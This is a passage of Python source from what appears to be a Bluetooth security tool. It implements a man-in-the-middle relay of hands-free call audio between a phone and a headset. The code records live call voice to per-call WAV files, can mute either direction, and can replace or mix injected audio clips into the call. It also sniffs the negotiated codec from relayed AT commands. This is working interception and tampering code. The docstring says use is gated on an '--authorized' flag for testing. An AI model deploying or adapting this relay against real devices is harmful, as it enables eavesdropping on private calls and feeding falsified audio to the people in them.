    ``mix`` sums the two PCM frames (CVSD narrowband only — wideband falls back to replace since the
    encoded bitstream can't be mixed without a decode). Non-looping: once the clip is exhausted the
    direction resumes real passthrough. Thread-confined to one ``_pipe`` direction (per call)."""

    def __init__(self, frames, *, mode: str = "replace", loop: bool = False, wideband: bool = False):
        self._frames = frames
        self._mode = (mode or "replace").lower()
        self._loop = bool(loop)
        self._wideband = bool(wideband)
        self._i = 0
        self.injected = 0

    def active(self) -> bool:
        return bool(self._frames) and (self._loop or self._i < len(self._frames))

    def apply(self, real_frame: bytes) -> bytes:
        """Return the frame to forward for this cycle (advances the clip by one frame)."""
        if self._i >= len(self._frames):
            if not self._loop:
                return real_frame
            self._i = 0
        inj = self._frames[self._i]
        self._i += 1
        self.injected += 1
        if self._mode == "mix" and not self._wideband:
            return _mix_pcm16(real_frame, inj)
        return inj


def _prepare_inject_frames(wav_path: str, codec: str) -> Dict[str, Any]:
    """Load + encode a WAV into same-size SCO frames for injection. Returns
    ``{"frames": [...], "wideband": bool}`` or ``{"error": msg}`` (reusing ``_prepare_inject``)."""
    prep = _prepare_inject(wav_path, codec)
    if prep.get("error"):
        return {"error": prep["error"]}
    if prep.get("wideband"):
        return {"frames": prep.get("packets", []), "wideband": True}
    packets, _period = _cvsd_packets(prep.get("pcm", b""), _CVSD_FRAME_BYTES)
    return {"frames": packets, "wideband": False}


class NegotiatedCodec:
    """Thread-safe latch for the HFP codec the AT plane negotiated, so the SCO relay can open its
    (e)SCO air-mode to match (``--audio-codec auto``) instead of a static flag.

    Fed each relayed AT line via :meth:`observe` (wired to ``run_hfp_mitm``'s record sink); it tracks
    the most recent ``+BCS: <id>`` / ``AT+BCS=<id>`` codec selection (HFP v1.9 App. B: 1=CVSD, 2=mSBC,
    3=LC3-SWB). :meth:`resolve` returns the current air-codec token, defaulting to the mandatory
    ``"cvsd"`` until a selection is seen.
    """

    _BCS_RE = re.compile(r"(?:\+BCS:\s*|AT\+BCS=)(\d+)")

    def __init__(self, default: str = "cvsd"):
        self._lock = threading.Lock()
        self._token = str(default or "cvsd").lower()

    def observe(self, rec) -> None:
        """Sniff a relayed-line record (``{"line": ...}``) or raw string for a ``+BCS`` selection."""
        try:
            line = rec.get("line", "") if isinstance(rec, dict) else str(rec)
        except Exception:  # noqa: BLE001
            return
        m = self._BCS_RE.search(line or "")
        if not m:
            return
        tok = _CODEC_ID_TO_TOKEN.get(int(m.group(1)))
        if tok:
            with self._lock:
                self._token = tok

    def resolve(self) -> str:
        with self._lock:
            return self._token


class _ScoCallRecorder:
    """Per-call forensic tee of the relayed (e)SCO audio to WAV / encoded sidecars (``--record-audio``).

    One instance per call; :meth:`tee` (the pump's ``record_audio`` callback) buffers each relayed
    frame per direction, and :meth:`finalize` writes the files at call-end — reusing the capture
    finalisers: CVSD frames are 8 kHz/16-bit **linear PCM** (controller-run codec) → written straight
    to a WAV; mSBC/LC3 Transparent frames are the **encoded bitstream** → an ``.msbc`` sidecar
    (decoded to a 16 kHz WAV when libsbc is present, matching :func:`capture_link_to_wav`).
    """

    def __init__(self, record_dir: str, codec: str, call_idx: int):
        self._dir = record_dir
        self._codec = str(codec or "cvsd").lower()
        self._idx = int(call_idx)
        self._bufs: Dict[str, bytearray] = {"frames_p2h": bytearray(), "frames_h2p": bytearray()}

    def tee(self, key: str, frame: bytes) -> None:
        buf = self._bufs.get(key)
        if buf is not None:
            buf += frame

    def finalize(self) -> Dict[str, str]:
        """Write buffered audio to files; returns ``{direction_key: path}`` for what was written."""
        import os
        try:
            os.makedirs(self._dir, exist_ok=True)
        except OSError:
            return {}
        written: Dict[str, str] = {}
        label = {"frames_p2h": "p2h", "frames_h2p": "h2p"}
        is_wb = _codec_is_transparent(self._codec)
        for key, raw in self._bufs.items():
            if not raw:
                continue
            base = os.path.join(self._dir, f"call{self._idx:02d}_{label.get(key, key)}")
            wav = base + ".wav"
            try:
                if not is_wb:
                    write_pcm_to_wav(wav, bytes(raw))             # CVSD = 8 kHz linear PCM
                    written[key] = wav
                    continue
                sidecar = base + ".msbc"
                with open(sidecar, "wb") as fh:
                    fh.write(bytes(raw))
                written[key] = sidecar
                try:
                    from bleep.ble_ops.audio.msbc import (
                        msbc_available, deframe_msbc, decode_msbc_frames)
                    if msbc_available():
                        pcm = decode_msbc_frames(deframe_msbc(bytes(raw)))
                        write_pcm_to_wav(wav, pcm, rate=MSBC_RATE)
                        written[key] = wav
                except Exception:  # noqa: BLE001 — keep the sidecar; never crash the relay
                    pass
            except OSError:
                continue
        return written


def sco_relay(*, phone_adapter, headset_mac: str, headset_adapter, codec: str = "cvsd",
              stop, accept_poll: float = 1.0, connect_timeout: float = 8.0,
              record_audio=None, record_dir=None, codec_source=None, mute=None,
              inject=None) -> Dict[str, int]:
    """MITM 3c — relay call audio between a phone (AG) and a headset (HF).

    *phone_adapter* / *headset_adapter* are the controllers already holding the respective ACL
    links (``hciX`` or BD-address). Loop until *stop*: listen for the phone's AG-initiated (e)SCO
    on the phone adapter; on each accepted link, originate the (e)SCO to the headset on the headset
    adapter, then pump frames both ways (``_sco_relay_pump``) until that call's audio ends; then
    re-arm for the next call. *codec* selects the (e)SCO air-mode on **both** legs — ``"cvsd"``
    (narrowband, the MVP) or a wideband token (Transparent). Returns relayed-frame counts.

    *record_dir*, when given, tees each call's relayed audio to per-call files there
    (:class:`_ScoCallRecorder`: CVSD → WAV, mSBC → ``.msbc`` sidecar). *record_audio* is an optional
    extra per-frame callback (chained with the recorder). *codec_source*, when given, is a callable
    returning the currently-negotiated air-codec token (from the AT plane's ``+BCS`` —
    :class:`NegotiatedCodec`); the listener re-arms its air-mode to match between calls
    (``--audio-codec auto``), a no-op while the class is unchanged (e.g. a CVSD-only headset).

    *mute*, when given (``"uplink"``/``"downlink"``/``"both"``, or a collection), drops that
    direction's frames instead of forwarding them — the audio analog of the AT-plane ``--block``
    (the far end hears silence/dropout); muted frames are still read and recorded, only not written.

    *inject*, when given, maps a direction key (``"frames_h2p"`` = toward the phone / uplink,
    ``"frames_p2h"`` = toward the headset / downlink) to ``{"wav": path, "mode": "replace"|"mix",
    "loop": bool}`` — while the clip plays, the forwarded frame to that side is replaced (or PCM-mixed,
    CVSD only) with the WAV audio: the audio analog of AT ``--rewrite``. The WAV must be 8 kHz/16-bit/
    mono for CVSD. A fresh injector is built per call (so each call replays the clip from the start).

    Both legs must use the same codec for verbatim passthrough (the semantic relay forces this).
    ROE: carries real call voice — callers gate on ``--authorized``.
    """
    from bleep.protocols.sco import sco_listen, sco_connect, ScoLink

    current_codec = str(codec or "cvsd").lower()
    transparent = _codec_is_transparent(current_codec)
    phone_src = _resolve_src(phone_adapter)
    headset_src = _resolve_src(headset_adapter)
    mute_keys = _mute_keys_for(mute)
    # Pre-load + chunk each --inject-audio clip once (per-call injectors wrap the shared frames).
    inject_specs: Dict[str, Dict[str, Any]] = {}
    for _dkey, _spec in (inject or {}).items():
        prep = _prepare_inject_frames(_spec.get("wav"), current_codec)
        if prep.get("error"):
            print_and_log(f"[sco-relay] --inject-audio {_spec.get('wav')} ({_dkey}): "
                          f"{prep['error']}", LOG__USER)
            continue
        inject_specs[_dkey] = {"frames": prep["frames"], "wideband": prep["wideband"],
                               "mode": _spec.get("mode", "replace"), "loop": bool(_spec.get("loop"))}
    stats: Dict[str, int] = {"calls": 0, "frames_p2h": 0, "frames_h2p": 0}

    def _open_listener(is_transparent: bool):
        lsn = sco_listen(phone_src or "00:00:00:00:00:00", transparent=is_transparent)
        try:
            lsn.settimeout(accept_poll)
        except OSError:
            pass
        return lsn

    try:
        listener = _open_listener(transparent)
    except OSError as exc:
        print_and_log(f"[sco-relay] cannot listen for the phone (e)SCO on {phone_adapter}: {exc}",
                      LOG__USER)
        return stats
    print_and_log(f"[sco-relay] armed — phone(e)SCO={phone_adapter} headset={headset_mac}"
                  f"@{headset_adapter} codec={current_codec}"
                  f"{' (auto-detect)' if codec_source is not None else ''}"
                  f"{' (record→' + str(record_dir) + ')' if record_dir else ''}"
                  f"{' (MUTE ' + ','.join(sorted(mute_keys)) + ')' if mute_keys else ''}"
                  f"{' (INJECT ' + ','.join(sorted(inject_specs)) + ')' if inject_specs else ''} "
                  "(Ctrl-C/stop to end)", LOG__USER)
    try:
        while not stop.is_set():
            # 0) codec auto-detect: if the AT plane renegotiated to a different air-mode class
            #    (CVSD↔Transparent), re-arm the listener so the phone's next (e)SCO is accepted in
            #    the matching mode. No-op when the class is unchanged (e.g. CVSD-only bench).
            if codec_source is not None:
                newc = (codec_source() or current_codec).lower()
                if _codec_is_transparent(newc) != transparent:
                    try:
                        listener.close()
                    except OSError:
                        pass
                    transparent = _codec_is_transparent(newc)
                    try:
                        listener = _open_listener(transparent)
                    except OSError as exc:
                        print_and_log(f"[sco-relay] re-arm for codec {newc} failed: {exc}", LOG__USER)
                        return stats
                    print_and_log(f"[sco-relay] codec auto-detect → {newc} (air-mode re-armed)",
                                  LOG__USER)
                current_codec = newc
            # 1) wait for the phone to bring up the call (e)SCO (poll so stop stays responsive)
            try:
                conn, _addr = listener.accept()
            except (socket.timeout, OSError):
                continue
            phone_link = ScoLink(conn, adapter=phone_src)
            print_and_log("[sco-relay] phone (e)SCO up — originating headset (e)SCO", LOG__USER)
            # 2) originate the (e)SCO to the headset (BLEEP is the AG on that side)
            try:
                hs_sock = sco_connect(headset_mac, src=headset_src, timeout=connect_timeout,
                                      transparent=transparent)
            except OSError as exc:
                print_and_log(f"[sco-relay] headset (e)SCO connect failed ({exc}); waiting for the "
                              "next call", LOG__USER)
                phone_link.close()
                continue
            headset_link = ScoLink(hs_sock, adapter=headset_src)
            stats["calls"] += 1
            print_and_log(f"[sco-relay] call {stats['calls']}: both (e)SCO up — relaying audio",
                          LOG__USER)
            # 3) pump until this call's audio ends (with in-pump instrumentation + optional tee)
            call_metrics: Dict[str, Any] = {}
            rec = _ScoCallRecorder(record_dir, current_codec, stats["calls"]) if record_dir else None
            if rec is not None and record_audio is not None:
                def _frame_cb(key, frame, _r=rec, _ra=record_audio):
                    _r.tee(key, frame)
                    _ra(key, frame)
            elif rec is not None:
                _frame_cb = rec.tee
            else:
                _frame_cb = record_audio
            injectors = {k: _AudioInjector(s["frames"], mode=s["mode"], loop=s["loop"],
                                           wideband=s["wideband"])
                         for k, s in inject_specs.items()}
            try:
                _sco_relay_pump(phone_link, headset_link, stop, stats, _frame_cb,
                                metrics=call_metrics, mute_keys=mute_keys, injectors=injectors)
            finally:
                phone_link.close()
                headset_link.close()
            if rec is not None:
                written = rec.finalize()
                if written:
                    print_and_log("[sco-relay] recorded call audio → "
                                  + ", ".join(sorted(written.values())), LOG__USER)
            print_and_log(f"[sco-relay] call {stats['calls']} audio ended "
                          f"(p→h={stats['frames_p2h']} h→p={stats['frames_h2p']} frames)", LOG__USER)
            # instrumentation summary — jitter/underruns/backpressure measured from INSIDE the
            # relay (no btmon). Clean metrics here + still-degraded audio ⇒ the inherent
            # double-CVSD transcode floor, not a host-side relay defect.
            for _key in ("frames_p2h", "frames_h2p"):
                fin = _finalize_metrics(call_metrics.get(_key, _new_dir_metrics()))
                stats[f"metrics_{_key}"] = fin
                print_and_log("[sco-relay] " + _format_metrics(_key, fin), LOG__USER)
    finally:
        try:
            listener.close()
        except OSError:
            pass
    return stats
